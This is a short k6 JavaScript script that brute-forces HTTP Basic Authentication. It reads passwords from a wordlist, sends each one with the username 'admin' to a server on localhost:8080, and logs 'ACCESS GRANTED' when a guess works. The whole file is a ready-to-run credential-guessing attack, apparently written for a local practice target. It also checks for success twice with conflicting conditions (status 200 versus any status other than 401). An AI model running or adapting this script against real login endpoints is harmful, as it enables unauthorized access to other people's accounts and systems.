import http from 'k6/http';
import { sleep } from 'k6';
import encoding from 'k6/encoding'; // We need this for Base64

const words = open('./wordlist.txt').split('\n');

export const options = {
    vus: 1,
    iterations: words.length,
};

export default function () {
    // Get the current word from the list based on the iteration number
    let password = words[__ITER].trim();
    let username = 'admin';

    // Correct way to call Base64 encoding in k6
    let encodedCredentials = encoding.b64encode(`${username}:${password}`);
    
    let params = {
        headers: {
            Authorization: `Basic ${encodedCredentials}`,
        },
    };

    let res = http.get('http://localhost:8080/', params);

    if (res.status === 200) {
        console.log(`🔓 ACCESS GRANTED! Password found: ${password}`);
    } else {
        console.log(`❌ Attempt failed: ${password} (Status: ${res.status})`);
    }

    sleep(0.5); 

    if (res.status !== 401) {
    console.log(`🔓 ACCESS GRANTED! Password found: ${password} (Status: ${res.status})`);
} else {
    console.log(`❌ Attempt failed: ${password} (Status: ${res.status})`);
}

}

